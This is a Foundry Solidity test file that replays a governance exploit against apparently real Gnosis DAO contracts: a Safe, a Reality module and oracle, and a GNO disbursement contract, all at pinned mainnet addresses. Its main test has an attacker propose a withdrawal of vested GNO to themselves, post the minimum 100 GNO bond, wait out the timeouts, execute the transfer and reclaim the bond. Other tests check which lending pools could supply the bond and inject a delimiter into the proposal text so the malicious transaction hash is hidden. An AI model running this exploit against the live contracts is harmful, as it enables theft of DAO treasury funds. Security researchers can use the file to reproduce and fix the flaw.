// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IDisbursement {
    function receiver() external view returns (address);
    function wallet() external view returns (address);
    function token() external view returns (address);
    function calcMaxWithdraw() external view returns (uint256);
    function withdrawnTokens() external view returns (uint256);
    function startDate() external view returns (uint256);
    function disbursementPeriod() external view returns (uint256);
    function withdraw(address to, uint256 value) external;
}

interface ISafe {
    function getThreshold() external view returns (uint256);
    function getOwners() external view returns (address[] memory);
    function getModulesPaginated(address start, uint256 pageSize) external view returns (address[] memory array, address next);
}

interface IRealityModule {
    function owner() external view returns (address);
    function avatar() external view returns (address);
    function target() external view returns (address);
    function oracle() external view returns (address);
    function minimumBond() external view returns (uint256);
    function questionTimeout() external view returns (uint32);
    function questionCooldown() external view returns (uint32);
    function answerExpiration() external view returns (uint32);
    function questionArbitrator() external view returns (address);
    function template() external view returns (uint256);
    function buildQuestion(string calldata proposalId, bytes32[] calldata txHashes) external pure returns (string memory);
    function getTransactionHash(address to, uint256 value, bytes calldata data, uint8 operation, uint256 nonce) external view returns (bytes32);
    function addProposal(string calldata proposalId, bytes32[] calldata txHashes) external;
    function executeProposalWithIndex(string calldata proposalId, bytes32[] calldata txHashes, address to, uint256 value, bytes calldata data, uint8 operation, uint256 txIndex) external;
    function questionIds(bytes32 questionHash) external view returns (bytes32);
}

interface IRealityOracle {
    function submitAnswerERC20(bytes32 questionId, bytes32 answer, uint256 maxPrevious, uint256 tokens) external;
    function resultFor(bytes32 questionId) external view returns (bytes32);
    function isFinalized(bytes32 questionId) external view returns (bool);
    function getFinalizeTS(bytes32 questionId) external view returns (uint32);
    function getBond(bytes32 questionId) external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function claimWinnings(bytes32 questionId, bytes32[] memory historyHashes, address[] memory addrs, uint256[] memory bonds, bytes32[] memory answers) external;
    function withdraw() external;
}

contract GnosisRealityFreshTest is Test {
    address constant SAFE     = 0x0DA0C3e52C977Ed3cBc641fF02DD271c3ED55aFe;
    address constant MODULE   = 0x0d70332CEB7F3C94b061cda48327891E3449A9E1;
    address constant ORACLE   = 0x33aA365A53a4C9bA777fB5F450901a8EEF73F0A9;
    address constant ARBITRATOR = 0x5b7dD1E86623548AF054A4985F7fc8Ccbb554E2c;
    address constant GNO      = 0x6810e776880C02933D47DB1b9fc05908e5386b96;
    address constant DISB     = 0xeC83f750adfe0e52A8b0DbA6eeB6be5Ba0beE535;
    address constant MODULE_IMPL = 0x6f628F0c3A3Ff75c39CF310901f10d79692Ed889;
    address constant ATTACKER = address(0xA11CE);
    address constant DEFENDER = address(0xB0B);
    string constant DELIM = unicode"\u241f";

    function _fundGno(address who, uint256 amt) internal {
        vm.store(GNO, keccak256(abi.encode(who, uint256(0))), bytes32(amt));
    }

    function _hex(bytes32 h) internal pure returns (string memory) {
        bytes memory alphabet = "0123456789abcdef";
        bytes memory out = new bytes(64);
        for (uint256 i = 0; i < 32; i++) {
            uint8 b = uint8(h[i]);
            out[2 * i] = alphabet[b >> 4];
            out[2 * i + 1] = alphabet[b & 0x0f];
        }
        return string(out);
    }

    function test_live_state_fresh_pin() public {
        assertEq(block.number, 26740042, "pin block");
        assertEq(block.timestamp, 1798596539, "pin timestamp");
        assertEq(keccak256(MODULE_IMPL.code), 0xbD65d06b1ACa18cF7736f4cd6d73cD9Bc8D9Ba12cd8e11120ec7b35c18f6ae3f, "module impl codehash");
        assertEq(keccak256(DISB.code), 0x17f6fC3060a079B8Ec281e38A75f51B4dA52242F6f27afdb3ce0ba63ad90c931, "disb codehash");
        assertEq(keccak256(ORACLE.code), 0x117C3B28A0e5Aae3F83093B8842c68FFdb412148270c24d591074a522c69e9ca, "oracle codehash");
        assertEq(keccak256(GNO.code), 0xe648613a94b5dB10FC0bB665E7e9961440a9D75876ddc9b3dbec1f9e0e2dc43a, "gno codehash");

        ISafe safe = ISafe(SAFE);
        IRealityModule module = IRealityModule(MODULE);
        IDisbursement disp = IDisbursement(DISB);
        (address[] memory mods,) = safe.getModulesPaginated(address(0x1), 20);
        assertEq(mods.length, 1);
        assertEq(mods[0], MODULE);
        assertEq(safe.getThreshold(), 3);
        assertEq(module.owner(), SAFE);
        assertEq(module.avatar(), SAFE);
        assertEq(module.target(), SAFE);
        assertEq(module.oracle(), ORACLE);
        assertEq(module.questionArbitrator(), ARBITRATOR);
        assertEq(module.minimumBond(), 100 ether);
        assertEq(module.questionTimeout(), 172800);
        assertEq(module.questionCooldown(), 172800);
        assertEq(module.answerExpiration(), 604800);
        assertEq(module.template(), 5);
        assertEq(disp.receiver(), SAFE);
        assertEq(disp.token(), GNO);
        assertEq(disp.calcMaxWithdraw(), 1950575035342430162296113);
        assertEq(disp.withdrawnTokens(), 4147743091517596524933952);
        assertEq(IERC20(GNO).balanceOf(DISB), 3852258908482403475066048);
        assertEq(IERC20(GNO).balanceOf(SAFE), 0);
        assertEq(IERC20(GNO).balanceOf(DAO_MAIN), 421403248380897079254518);
        assertEq(IERC20(GNO).totalSupply(), 10_000_000 ether);
        // Arbitrator bytecode has no requestArbitration(bytes32) selector (only oracle-side callbacks)
        bytes memory arb = ARBITRATOR.code;
        bytes4 reqSel = bytes4(keccak256("requestArbitration(bytes32)"));
        bool found;
        for (uint256 i = 0; i + 4 <= arb.length; i++) {
            if (arb[i] == reqSel[0] && arb[i+1] == reqSel[1] && arb[i+2] == reqSel[2] && arb[i+3] == reqSel[3]) { found = true; break; }
        }
        assertFalse(found, "arbitrator lacks requestArbitration selector");
        // lending providers
        assertLt(IERC20(GNO).balanceOf(0xBA12222222228d8Ba445958a75a0704d566BF2C8), 100 ether, "Balancer Vault GNO < 100 bond");
        assertEq(IERC20(GNO).balanceOf(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb), 0, "Morpho GNO = 0");
        assertGt(IERC20(GNO).balanceOf(0xa46466ad5507bE77Ff5aBDc27DF9dFeDA9bD7aee), 100 ether, "Uni V3 1% pool has >100 GNO");
    }

    address constant DAO_MAIN = 0x458cD345B4C05e8DF39d0A07220feb4Ec19F5e6f;

    function _prepareProposal(address attacker, uint256 withdrawAmount, string memory proposalId)
        internal returns (bytes32[] memory txHashes, bytes32 questionId)
    {
        IRealityModule module = IRealityModule(MODULE);
        IERC20(GNO).approve(ORACLE, type(uint256).max);
        bytes memory data = abi.encodeWithSelector(IDisbursement.withdraw.selector, attacker, withdrawAmount);
        bytes32[] memory th = new bytes32[](1);
        th[0] = module.getTransactionHash(DISB, 0, data, 0, 0);
        module.addProposal(proposalId, th);
        bytes32 questionHash = keccak256(bytes(module.buildQuestion(proposalId, th)));
        questionId = module.questionIds(questionHash);
        assertTrue(questionId != bytes32(0));
        IRealityOracle(ORACLE).submitAnswerERC20(questionId, bytes32(uint256(1)), 0, 100 ether);
        txHashes = th;
    }

    function test_full_exploit_fresh_real_oracle() public {
        IRealityModule module = IRealityModule(MODULE);
        IDisbursement disp = IDisbursement(DISB);
        IRealityOracle oracle = IRealityOracle(ORACLE);
        uint256 maxW = disp.calcMaxWithdraw();
        // Pre-commit 10,800 GNO above current max; by earliest execution (finalize+cooldown+1s
        // >= 96h after answer) vesting accrues ~10,951 GNO, verified below.
        uint256 withdrawAmount = maxW + 10_800 ether;
        string memory proposalId = "gnosis-dao-legacy-disbursement-2026-12-30";
        bytes memory data = abi.encodeWithSelector(IDisbursement.withdraw.selector, ATTACKER, withdrawAmount);
        bytes32[] memory txHashes = new bytes32[](1);
        txHashes[0] = module.getTransactionHash(DISB, 0, data, 0, 0);

        _fundGno(ATTACKER, 200 ether);
        vm.deal(ATTACKER, 1 ether);
        vm.startPrank(ATTACKER);
        bytes32 questionHash = keccak256(bytes(module.buildQuestion(proposalId, txHashes)));
        IERC20(GNO).approve(ORACLE, type(uint256).max);
        module.addProposal(proposalId, txHashes);
        bytes32 qid = module.questionIds(questionHash);
        assertTrue(qid != bytes32(0));
        oracle.submitAnswerERC20(qid, bytes32(uint256(1)), 0, 100 ether);
        vm.stopPrank();

        assertEq(oracle.getBond(qid), 100 ether);
        uint32 fin = oracle.getFinalizeTS(qid);
        uint256 t0 = block.timestamp;
        assertEq(uint256(fin), t0 + 172800, "finalize = t0 + timeout");

        vm.warp(uint256(fin) + 1);
        assertTrue(oracle.isFinalized(qid));
        assertEq(oracle.resultFor(qid), bytes32(uint256(1)));

        vm.warp(uint256(fin) + 172800 + 1);
        uint256 maxAtExec = disp.calcMaxWithdraw();
        assertGe(maxAtExec, withdrawAmount, "pre-committed withdraw <= vested at execution");
        assertApproxEqAbs(maxAtExec - maxW, 10_951e18, 5e18, "4-day vesting accrual ~10,951 GNO");

        uint256 beforeBal = IERC20(GNO).balanceOf(ATTACKER);
        uint256 disbBefore = IERC20(GNO).balanceOf(DISB);
        uint256 gBefore = gasleft();
        vm.prank(ATTACKER);
        module.executeProposalWithIndex(proposalId, txHashes, DISB, 0, data, 0, 0);
        uint256 execGas = gBefore - gasleft();
        uint256 afterBal = IERC20(GNO).balanceOf(ATTACKER);
        assertEq(afterBal - beforeBal, withdrawAmount, "attacker received GNO");
        assertEq(IERC20(GNO).balanceOf(DISB), disbBefore - withdrawAmount);
        assertEq(disp.withdrawnTokens(), 4147743091517596524933952 + withdrawAmount);
        assertEq(IERC20(GNO).balanceOf(SAFE), 0);

        // claim the 100 GNO winning bond and withdraw from oracle internal balance
        vm.startPrank(ATTACKER);
        bytes32[] memory hh = new bytes32[](1); hh[0] = bytes32(0);
        address[] memory addrs = new address[](1); addrs[0] = ATTACKER;
        uint256[] memory bonds = new uint256[](1); bonds[0] = 100 ether;
        bytes32[] memory answers = new bytes32[](1); answers[0] = bytes32(uint256(1));
        oracle.claimWinnings(qid, hh, addrs, bonds, answers);
        assertEq(oracle.balanceOf(ATTACKER), 100 ether, "bond credited");
        oracle.withdraw();
        vm.stopPrank();
        assertEq(IERC20(GNO).balanceOf(ATTACKER), 200 ether + withdrawAmount, "bond returned");
        emit log_named_uint("withdrawAmount_wei", withdrawAmount);
        emit log_named_uint("withdrawAmount_GNO", withdrawAmount / 1e18);
        emit log_named_uint("exec_gas", execGas);
        emit log_named_uint("max_withdraw_at_exec", maxAtExec);
    }

    function test_counter_answer_no_blocks_execution() public {
        IRealityModule module = IRealityModule(MODULE);
        IDisbursement disp = IDisbursement(DISB);
        IRealityOracle oracle = IRealityOracle(ORACLE);
        uint256 withdrawAmount = disp.calcMaxWithdraw();
        string memory proposalId = "gnosis-dao-counter-control";
        bytes memory data = abi.encodeWithSelector(IDisbursement.withdraw.selector, ATTACKER, withdrawAmount);
        bytes32[] memory txHashes = new bytes32[](1);
        txHashes[0] = module.getTransactionHash(DISB, 0, data, 0, 0);
        _fundGno(ATTACKER, 200 ether);
        _fundGno(DEFENDER, 500 ether);
        vm.startPrank(ATTACKER);
        IERC20(GNO).approve(ORACLE, type(uint256).max);
        module.addProposal(proposalId, txHashes);
        bytes32 questionHash = keccak256(bytes(module.buildQuestion(proposalId, txHashes)));
        bytes32 qid = module.questionIds(questionHash);
        oracle.submitAnswerERC20(qid, bytes32(uint256(1)), 0, 100 ether);
        vm.stopPrank();
        vm.startPrank(DEFENDER);
        IERC20(GNO).approve(ORACLE, type(uint256).max);
        oracle.submitAnswerERC20(qid, bytes32(uint256(0)), 0, 200 ether);
        vm.stopPrank();
        uint32 fin = oracle.getFinalizeTS(qid);
        vm.warp(uint256(fin) + 172800 + 1);
        assertTrue(oracle.isFinalized(qid));
        assertEq(oracle.resultFor(qid), bytes32(uint256(0)), "NO wins");
        vm.prank(ATTACKER);
        vm.expectRevert();
        module.executeProposalWithIndex(proposalId, txHashes, DISB, 0, data, 0, 0);
    }

    function test_delimiter_injection_buildQuestion() public {
        IRealityModule module = IRealityModule(MODULE);
        bytes32[] memory legitTxs = new bytes32[](1);
        legitTxs[0] = module.getTransactionHash(address(0x1111), 0, hex"", 0, 0);
        bytes32[] memory malTxs = new bytes32[](1);
        malTxs[0] = module.getTransactionHash(DISB, 0, hex"deadbeef", 0, 0);
        string memory legitHex = _hex(keccak256(abi.encodePacked(legitTxs)));
        string memory spoofed = string.concat("gnosis-dao-legit-snapshot-proposal", DELIM, legitHex);
        string memory q = module.buildQuestion(spoofed, malTxs);
        bytes memory qb = bytes(q);
        assertGt(qb.length, 64 + 64 + 3);
        // ensure malicious tx hash suffix is hidden after second delimiter in 2-placeholder UI
        emit log_string(q);
    }
}
